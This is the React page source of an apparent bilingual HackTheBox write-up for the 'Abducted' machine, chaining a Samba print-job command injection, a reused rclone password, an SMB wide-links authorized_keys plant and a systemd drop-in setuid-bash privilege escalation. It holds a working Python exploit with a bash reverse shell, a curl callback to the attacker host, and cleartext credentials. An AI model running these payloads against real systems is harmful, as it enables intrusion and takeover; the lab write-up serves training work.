import { Terminal, Key, Server, Shield, Network } from "lucide-react";
import { RevealFlagBlock } from "@/components/RevealFlag";
import { PageHeader } from "@/components/PageHeader";

import { T } from "@/components/T";
function CodeBlock({
  children,
  title,
  result,
}: {
  children: string;
  title?: React.ReactNode;
  result?: boolean;
}) {
  const label = result ? <T fr="Résultat" en="Output" /> : title;
  return (
    <div className="my-4">
      {label && (
        <p className={`mb-1 text-xs font-mono ${result ? "text-primary" : "text-muted-foreground"}`}>
          {label}
        </p>
      )}
      <pre className="overflow-x-auto rounded-lg border border-border bg-card p-4 font-mono text-sm text-muted-foreground">
        <code className="whitespace-pre">{children}</code>
      </pre>
    </div>
  );
}

export const metadata = {
  title: "Abducted | Writeup HTB | 0xbbuddha",
  description:
    "Writeup de la machine Abducted (HackTheBox, Medium, Linux) - CVE-2026-4480 Samba print injection, rclone credentials, wide links SMB, escalade polkit systemd.",
};

export default function WriteupAbductedPage() {
  return (
    <div className="mx-auto max-w-4xl px-4 py-8 sm:px-6 lg:px-10 lg:py-10">
      <PageHeader
        eyebrow="Writeup"
        title="Abducted"
        description={<T fr="Serveur Samba qui expose un printer en guest. CVE-2026-4480 : le nom du job d'impression atterrit non échappé dans une commande shell, ce qui donne un RCE sans credentials via le pipe spoolss. Ensuite : rclone.conf world-readable avec mot de passe réutilisé, share SMB avec force user + wide links pour planter une authorized_keys, et privesc via drop-in systemd avec polkit." en="A Samba server exposing a printer to guests. CVE-2026-4480: the print job's name lands unescaped in a shell command, which gives RCE without credentials through the spoolss pipe. Then: a world-readable rclone.conf with a reused password, an SMB share with force user + wide links to plant an authorized_keys, and privesc through a systemd drop-in with polkit." />}
        breadcrumbs={[
          { label: "README", href: "/" },
          { label: "Writeups", href: "/writeups" },
          { label: "Abducted" },
        ]}
        stats={[
          { label: <T fr="Plateforme" en="Platform" />, value: "HackTheBox" },
          { label: <T fr="Difficulté" en="Difficulty" />, value: "Medium" },
          { label: "OS", value: "Linux" },
          { label: "Date", value: "2026-06-22" },
          { label: "Focus", value: "CVE-2026-4480 / rclone / wide links / polkit" },
        ]}
        logo={{ src: "/htb-abducted.png", alt: "Abducted HTB machine avatar" }}
      />

      <article className="mt-8 space-y-10">

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Network className="size-5 text-primary" />
            1. Enumération
          </>} en={<><Network className="size-5 text-primary" /> 1. Enumeration</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Nmap révèle deux services : SSH et Samba. Pas de service web. L&apos;énumération anonyme des
            shares Samba expose un printer <strong>HP-Reception</strong> accessible en guest, deux shares
            disque (<strong>projects</strong>, <strong>transfer</strong>) qui rejettent les connexions
            anonymes, et l&apos;IPC standard.
          </>} en={<>Nmap shows two services: SSH and Samba. No web service. Anonymous enumeration of the Samba shares exposes an <strong>HP-Reception</strong> printer open to guests, two disk shares (<strong>projects</strong>, <strong>transfer</strong>) that refuse anonymous connections, and the standard IPC.</>} /></p>
          <CodeBlock title="Scan">
{`nmap -sVC --open -Pn 10.129.28.173

PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 9.6p1 Ubuntu 3ubuntu13.16
139/tcp open  netbios-ssn Samba smbd 4
445/tcp open  netbios-ssn Samba smbd 4`}
          </CodeBlock>
          <CodeBlock title="Shares SMB (anonyme)">
{`smbclient -L //10.129.28.173 -N

  HP-Reception    Printer   Reception printer
  projects        Disk      Hartley Group Project Files
  transfer        Disk      Staff file transfer
  IPC$            IPC       IPC Service (Hartley Group Document Services)`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Le share printer <strong>HP-Reception</strong> est le seul accessible sans credentials -
            c&apos;est le vecteur d&apos;entrée.
          </>} en={<>The <strong>HP-Reception</strong> printer share is the only one reachable without credentials: that&apos;s the way in.</>} /></p>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Terminal className="size-5 text-primary" />
            2. Foothold - CVE-2026-4480
          </>} en={<><Terminal className="size-5 text-primary" /> 2. Foothold: CVE-2026-4480</>} /></h2>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            CVE-2026-4480 est une injection de commande dans le print subsystem de Samba. Quand un job
            se termine, Samba exécute la commande <code className="rounded bg-muted px-1">print command</code>{" "}
            configurée via <code className="rounded bg-muted px-1">system()</code>, en substituant{" "}
            <code className="rounded bg-muted px-1">%J</code> par le nom du document et{" "}
            <code className="rounded bg-muted px-1">%s</code> par le chemin du fichier spool. Aucun
            échappement n&apos;est appliqué sur <code className="rounded bg-muted px-1">%J</code> - c&apos;est
            le client qui le contrôle.
          </>} en={<>CVE-2026-4480 is a command injection in Samba&apos;s print subsystem. When a job finishes, Samba runs the configured <code className="rounded bg-muted px-1">print command</code>{" "} through <code className="rounded bg-muted px-1">system()</code>, replacing{" "} <code className="rounded bg-muted px-1">%J</code> with the document name and{" "} <code className="rounded bg-muted px-1">%s</code> with the spool file path. No escaping is applied to <code className="rounded bg-muted px-1">%J</code>, and the client controls it.</>} /></p>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            La commande configurée ici est{" "}
            <code className="rounded bg-muted px-1">/usr/local/bin/printaudit %J %s</code>. Avec{" "}
            <code className="rounded bg-muted px-1">{'document_name = "|sh"'}</code>, cela donne :
          </>} en={<>The command configured here is{" "} <code className="rounded bg-muted px-1">/usr/local/bin/printaudit %J %s</code>. With{" "} <code className="rounded bg-muted px-1">{'document_name = "|sh"'}</code>, that gives:</>} /></p>
          <CodeBlock title={<T fr="Commande exécutée côté serveur" en="Command run on the server" />}>
{`/usr/local/bin/printaudit | sh <spoolfile>`}
          </CodeBlock>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            Le fichier spool est exécuté comme un script shell. Le corps du spool, c&apos;est ce qu&apos;on
            envoie via <code className="rounded bg-muted px-1">WritePrinter</code> - aucune restriction.
          </>} en={<>The spool file is run as a shell script. The spool body is whatever we send through <code className="rounded bg-muted px-1">WritePrinter</code>, with no restriction.</>} /></p>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            La subtilité : <strong>smbclient et smbspool sanitisent</strong> les métacaractères shell en{" "}
            <code className="rounded bg-muted px-1">_</code> avant qu&apos;ils n&apos;atteignent le{" "}
            <code className="rounded bg-muted px-1">%J</code>. Pour injecter des caractères utiles, il
            faut parler directement au pipe RPC <code className="rounded bg-muted px-1">\pipe\spoolss</code>{" "}
            - c&apos;est exactement ce que font les bindings Python Samba.
          </>} en={<>The catch: <strong>smbclient and smbspool sanitize</strong> shell metacharacters into{" "} <code className="rounded bg-muted px-1">_</code> before they reach{" "} <code className="rounded bg-muted px-1">%J</code>. To inject useful characters, you have to talk to the RPC pipe <code className="rounded bg-muted px-1">\pipe\spoolss</code>{" "} directly, which is exactly what the Samba Python bindings do.</>} /></p>

          <h3 className="mb-3 mt-6 font-mono font-semibold text-foreground/80"><T fr={<>Vérification OOB</>} en={<>OOB check</>} /></h3>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            Avant le reverse shell, confirmation d&apos;exécution via un callback HTTP. On monte un serveur
            Python et on envoie un job avec <code className="rounded bg-muted px-1">curl</code> dans le corps du spool :
          </>} en={<>Before the reverse shell, confirming execution with an HTTP callback. We start a Python server and send a job with <code className="rounded bg-muted px-1">curl</code> in the spool body:</>} /></p>
          <CodeBlock title="Callback HTTP">
{`DATA = b"curl -s http://10.10.17.156:8080/pwned &\n"

# Résultat sur le serveur HTTP :
# 10.129.28.173 - "GET /pwned HTTP/1.1" 404 -  ← RCE confirmé`}
          </CodeBlock>

          <h3 className="mb-3 mt-6 font-mono font-semibold text-foreground/80"><T fr={<>Exploit</>} en={<>Exploit</>} /></h3>
          <CodeBlock title="exploit.py">
{`from samba.dcerpc import spoolss
from samba.param import LoadParm
from samba.credentials import Credentials

RHOST, LHOST, LPORT = "10.129.28.173", "10.10.17.156", 4444
DATA = ("bash -c 'bash -i >& /dev/tcp/%s/%d 0>&1' &\\n" % (LHOST, LPORT)).encode()

lp = LoadParm(); lp.load_default()
creds = Credentials(); creds.guess(lp); creds.set_anonymous()
iface = spoolss.spoolss(r"ncacn_np:%s[\\pipe\\spoolss]" % RHOST, lp, creds)

h = iface.OpenPrinter("\\\\\\\\%s\\\\HP-Reception" % RHOST, "",
                      spoolss.DevmodeContainer(), 0x00000008)
il = spoolss.DocumentInfo1()
il.document_name = "|sh"    # --> %J --> injection shell
il.output_file   = None
il.datatype      = "RAW"
ctr = spoolss.DocumentInfoCtr(); ctr.level = 1; ctr.info = il

iface.StartDocPrinter(h, ctr)
iface.StartPagePrinter(h)
iface.WritePrinter(h, DATA, len(DATA))
iface.EndPagePrinter(h)
iface.EndDocPrinter(h)       # déclenche l'exécution
iface.ClosePrinter(h)`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`connect to [10.10.17.156] from (UNKNOWN) [10.129.28.173] 55882
nobody@abducted:/var/spool/samba$ id
uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Key className="size-5 text-primary" />
            3. nobody {"->"} scott : rclone credentials
          </>} en={<><Key className="size-5 text-primary" /> 3. nobody {"->"} scott: rclone credentials</>} /></h2>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            Enumération du système depuis le shell <code className="rounded bg-muted px-1">nobody</code>.
            Un répertoire de backup hors-site est configuré dans{" "}
            <code className="rounded bg-muted px-1">/opt/offsite-backup/</code> et le fichier{" "}
            <code className="rounded bg-muted px-1">rclone.conf</code> est world-readable.
          </>} en={<>Enumerating the system from the <code className="rounded bg-muted px-1">nobody</code> shell. An off-site backup directory is set up in{" "} <code className="rounded bg-muted px-1">/opt/offsite-backup/</code> and the{" "} <code className="rounded bg-muted px-1">rclone.conf</code> file is world-readable.</>} /></p>
          <CodeBlock title="/opt/offsite-backup/rclone.conf">
{`[offsite]
type = sftp
host = backup.hartley-group.internal
user = svc-backup
pass = HZKAxfnMj-nLm59X9gpcC2ohjQL-WqVT6yRsNw
shell_type = unix`}
          </CodeBlock>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            rclone n&apos;encrypte pas les mots de passe - il les obscurcit en base64 réversible, et
            l&apos;outil lui-même peut les déchiffrer :
          </>} en={<>rclone doesn&apos;t encrypt passwords: it obscures them with reversible base64, and the tool itself can decode them:</>} /></p>
          <CodeBlock title={<T fr="Décodage" en="Decoding" />}>
{`rclone reveal HZKAxfnMj-nLm59X9gpcC2ohjQL-WqVT6yRsNw
# → iXzvcib3SrpZ`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Le mot de passe est réutilisé pour le compte <strong>scott</strong> en SSH :
          </>} en={<>The password is reused for the <strong>scott</strong> account over SSH:</>} /></p>
          <CodeBlock title="SSH scott">
{`ssh scott@10.129.28.173   # password: iXzvcib3SrpZ
uid=1000(scott) gid=1001(scott) groups=1001(scott)`}
          </CodeBlock>
          <RevealFlagBlock title="User flag">
{`REDACTED`}
          </RevealFlagBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Server className="size-5 text-primary" />
            4. scott {"->"} marcus : force user + wide links
          </>} en={<><Server className="size-5 text-primary" /> 4. scott {"->"} marcus: force user + wide links</>} /></h2>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            La configuration du share <strong>transfer</strong> contient deux paramètres clés :
          </>} en={<>The <strong>transfer</strong> share configuration has two key settings:</>} /></p>
          <CodeBlock title="/etc/samba/shares.conf (extrait)">
{`[transfer]
    path = /srv/transfer
    valid users = scott
    force user = marcus
    read only = no
    wide links = yes
    browseable = yes`}
          </CodeBlock>
          <CodeBlock title="/etc/samba/smb.conf (global)">
{`unix extensions = no
allow insecure wide links = yes`}
          </CodeBlock>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            <code className="rounded bg-muted px-1">force user = marcus</code> : toute opération fichier
            via ce share s&apos;exécute sous l&apos;identité <strong>marcus</strong>, indépendamment du
            compte authentifié.{" "}
            <code className="rounded bg-muted px-1">wide links = yes</code> couplé à{" "}
            <code className="rounded bg-muted px-1">allow insecure wide links</code> : Samba suit les
            symlinks même s&apos;ils sortent de l&apos;arborescence du share.
          </>} en={<><code className="rounded bg-muted px-1">force user = marcus</code>: every file operation through this share runs as <strong>marcus</strong>, whatever account authenticated.{" "} <code className="rounded bg-muted px-1">wide links = yes</code> together with{" "} <code className="rounded bg-muted px-1">allow insecure wide links</code>: Samba follows symlinks even when they leave the share&apos;s tree.</>} /></p>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            Scott est propriétaire de <code className="rounded bg-muted px-1">/srv/transfer</code>. Il
            peut y planter un symlink vers le home de marcus, puis écrire via smbclient - les fichiers
            créés appartiendront à <strong>marcus</strong>.
          </>} en={<>Scott owns <code className="rounded bg-muted px-1">/srv/transfer</code>. He can plant a symlink to marcus&apos;s home there, then write through smbclient: the files created will belong to <strong>marcus</strong>.</>} /></p>
          <CodeBlock title={<T fr="Génération clé SSH + symlink" en="SSH key generation + symlink" />}>
{`ssh-keygen -q -t ed25519 -N '' -f /tmp/k

# Symlink /srv/transfer/mh -> /home/marcus
ssh scott@10.129.28.173 'ln -sfn /home/marcus /srv/transfer/mh'`}
          </CodeBlock>
          <CodeBlock title={<T fr="Dépôt authorized_keys via smbclient" en="Dropping authorized_keys through smbclient" />}>
{`smbclient //10.129.28.173/transfer -U 'scott%iXzvcib3SrpZ' \\
  -c 'mkdir mh/.ssh; put /tmp/k.pub mh/.ssh/authorized_keys'

# putting file k.pub as \mh\.ssh\authorized_keys`}
          </CodeBlock>
          <CodeBlock title="SSH marcus">
{`ssh -i /tmp/k marcus@10.129.28.173
uid=1001(marcus) gid=1002(marcus) groups=1002(marcus),1000(operators)`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Shield className="size-5 text-primary" />
            5. marcus {"->"} root : drop-in systemd + polkit
          </>} en={<><Shield className="size-5 text-primary" /> 5. marcus {"->"} root: systemd drop-in + polkit</>} /></h2>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            Marcus est membre du groupe <strong>operators</strong>. Enumération de ce que ce groupe peut
            modifier :
          </>} en={<>Marcus is in the <strong>operators</strong> group. Enumerating what that group can modify:</>} /></p>
          <CodeBlock title={<T fr="Répertoire drop-in smbd" en="smbd drop-in directory" />}>
{`ls -ld /etc/systemd/system/smbd.service.d/
drwxrws--- 2 root operators 4096 /etc/systemd/system/smbd.service.d/`}
          </CodeBlock>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            Le bit <code className="rounded bg-muted px-1">s</code> (setgid) et les droits{" "}
            <code className="rounded bg-muted px-1">w</code> pour <strong>operators</strong> : marcus peut
            créer des fichiers <code className="rounded bg-muted px-1">.conf</code> dans ce répertoire.
            Tout <code className="rounded bg-muted px-1">*.conf</code> dans un{" "}
            <code className="rounded bg-muted px-1">.service.d/</code> est un systemd drop-in - fusionné
            avec le service au prochain rechargement. smbd tourne en <strong>root</strong>, donc
            un <code className="rounded bg-muted px-1">ExecStartPre</code> s&apos;exécute en root.
          </>} en={<>The <code className="rounded bg-muted px-1">s</code> bit (setgid) and the{" "} <code className="rounded bg-muted px-1">w</code> rights for <strong>operators</strong>: marcus can create <code className="rounded bg-muted px-1">.conf</code> files in this directory. Any <code className="rounded bg-muted px-1">*.conf</code> in a{" "} <code className="rounded bg-muted px-1">.service.d/</code> is a systemd drop-in, merged into the service on the next reload. smbd runs as <strong>root</strong>, so an <code className="rounded bg-muted px-1">ExecStartPre</code> runs as root.</>} /></p>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            Il reste un problème : écrire le drop-in est inutile si on ne peut pas recharger et redémarrer
            le service. Vérification des actions polkit disponibles sans authentification :
          </>} en={<>One problem left: writing the drop-in is useless if we can&apos;t reload and restart the service. Checking which polkit actions are allowed without authentication:</>} /></p>
          <CodeBlock title={<T fr="Enumération polkit" en="polkit enumeration" />}>
{`for action in $(pkaction); do
  pkcheck --action-id "$action" --process $$ 2>/dev/null && echo "ALLOWED: $action"
done

ALLOWED: org.freedesktop.systemd1.reload-daemon
# + règle conditionnelle sur smbd.service :
# systemctl restart smbd  → autorisé sans mot de passe`}
          </CodeBlock>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            Les deux conditions sont réunies : écriture du drop-in + restart autorisé. Le drop-in copie bash
            avec le bit setuid root avant que smbd ne démarre :
          </>} en={<>Both conditions are met: writing the drop-in + restart allowed. The drop-in copies bash with the setuid root bit before smbd starts:</>} /></p>
          <CodeBlock title="Drop-in systemd">
{`cat > /etc/systemd/system/smbd.service.d/override.conf <<'EOF'
[Service]
ExecStartPre=/bin/cp /bin/bash /tmp/.rb
ExecStartPre=/bin/chmod 4755 /tmp/.rb
EOF

systemctl daemon-reload
systemctl restart smbd`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`ls -la /tmp/.rb
-rwsr-xr-x 1 root root 1446024 /tmp/.rb

/tmp/.rb -p -c 'id'
uid=1001(marcus) gid=1002(marcus) euid=0(root) groups=1002(marcus),1000(operators)`}
          </CodeBlock>
          <RevealFlagBlock title="Root flag">
{`REDACTED`}
          </RevealFlagBlock>
        </section>

        <section className="rounded-lg border border-border bg-card p-6">
          <h3 className="font-mono font-semibold text-primary"><T fr={<>Récap</>} en={<>Recap</>} /></h3>
          <ul className="mt-2 list-inside list-disc space-y-1 text-sm text-muted-foreground">
            <li><T fr={<>Recon : SSH + Samba, share printer HP-Reception accessible en guest</>} en={<>Recon: SSH + Samba, HP-Reception printer share open to guests</>} /></li>
            <li><T fr={<>CVE-2026-4480 : pipe spoolss direct, <code className="rounded bg-muted px-1">{'document_name="|sh"'}</code>, corps du spool = reverse shell → <strong>nobody</strong></>} en={<>CVE-2026-4480: spoolss pipe directly, <code className="rounded bg-muted px-1">{'document_name="|sh"'}</code>, spool body = reverse shell → <strong>nobody</strong></>} /></li>
            <li><T fr={<>rclone.conf world-readable, <code className="rounded bg-muted px-1">rclone reveal</code> → <code className="rounded bg-muted px-1">iXzvcib3SrpZ</code> réutilisé SSH → <strong>scott</strong></>} en={<>World-readable rclone.conf, <code className="rounded bg-muted px-1">rclone reveal</code> → <code className="rounded bg-muted px-1">iXzvcib3SrpZ</code> reused over SSH → <strong>scott</strong></>} /></li>
            <li><T fr={<>SMB transfer : <code className="rounded bg-muted px-1">force user=marcus</code> + <code className="rounded bg-muted px-1">wide links</code>, symlink + authorized_keys → <strong>marcus</strong></>} en={<>SMB transfer: <code className="rounded bg-muted px-1">force user=marcus</code> + <code className="rounded bg-muted px-1">wide links</code>, symlink + authorized_keys → <strong>marcus</strong></>} /></li>
            <li><T fr={<>Groupe operators : drop-in smbd.service.d + polkit autorise restart → setuid bash → <strong>root</strong></>} en={<>operators group: smbd.service.d drop-in + polkit allows restart → setuid bash → <strong>root</strong></>} /></li>
          </ul>
        </section>

      </article>
    </div>
  );
}
